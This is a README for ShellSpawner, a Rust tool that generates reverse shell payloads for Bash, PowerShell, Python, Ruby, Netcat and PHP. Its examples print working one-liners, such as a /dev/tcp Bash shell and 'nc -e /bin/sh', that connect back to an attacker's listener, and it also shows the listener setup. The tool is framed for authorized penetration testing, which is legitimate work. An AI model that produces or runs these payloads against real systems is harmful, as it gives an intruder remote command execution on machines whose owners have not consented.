# ShellSpawner 🐚

<div align="center">

[![Rust](https://img.shields.io/badge/Rust-1.85+-dea584?style=flat&logo=rust)](https://www.rust-lang.org)
[![License](https://img.shields.io/badge/License-MIT-green.svg)](LICENSE)

**Reverse shell payload generator**

</div>

## Overview

ShellSpawner generates reverse shell payloads for multiple platforms and languages during authorized security assessments.

## Features

| Feature | Description |
|---------|-------------|
| 🐚 **Bash** | Unix shells |
| 🪟 **PowerShell** | Windows |
| 🐍 **Python** | Python scripts |
| 💎 **Ruby** | Ruby scripts |
| 🔌 **Netcat** | Traditional nc |
| 🐘 **PHP** | PHP web shells |

## Installation

```bash
cargo install shellspawner
```

## Quick Start

```bash
# Bash reverse shell
shellspawner bash -i 192.168.1.100 -p 4444

# PowerShell
shellspawner powershell -i 192.168.1.100 -p 4444

# Python
shellspawner python -i 192.168.1.100 -p 4444

# All shells
shellspawner all -i 192.168.1.100 -p 4444
```

## Commands

### Bash
```bash
shellspawner bash -i 10.0.0.1 -p 4444
🐚 Bash Reverse Shell:

   bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
```

### PowerShell
```bash
shellspawner powershell -i 10.0.0.1 -p 4444
🪟 PowerShell Reverse Shell:

   powershell -NoP -NonI -W Hidden -Exec Bypass -Command ...
```

### Python
```bash
shellspawner python -i 10.0.0.1 -p 4444
🐍 Python Reverse Shell:

   python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));...'
```

### Netcat
```bash
shellspawner netcat -i 10.0.0.1 -p 4444
🔌 Netcat Reverse Shell:

   nc -e /bin/sh 10.0.0.1 4444
   nc -e /bin/bash 10.0.0.1 4444
```

## Generate All
```bash
shellspawner all -i 10.0.0.1 -p 4444
🔥 ALL REVERSE SHELLS for 10.0.0.1:4444

=== BASH ===
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1

=== POWERSHELL ===
...

=== PYTHON ===
...
```

## Listener Setup

```bash
# Netcat listener
nc -lvnp 4444

# Empire/Covenant
# Use respective listeners
```

## Legal Warning

⚠️ **For authorized security testing only**. Always obtain written permission before testing any system you do not own.

## License

MIT License - see [LICENSE](LICENSE)

---

<div align="center">

Built with 🔥 by [Anvil](https://github.com/buildermaleon)

</div>
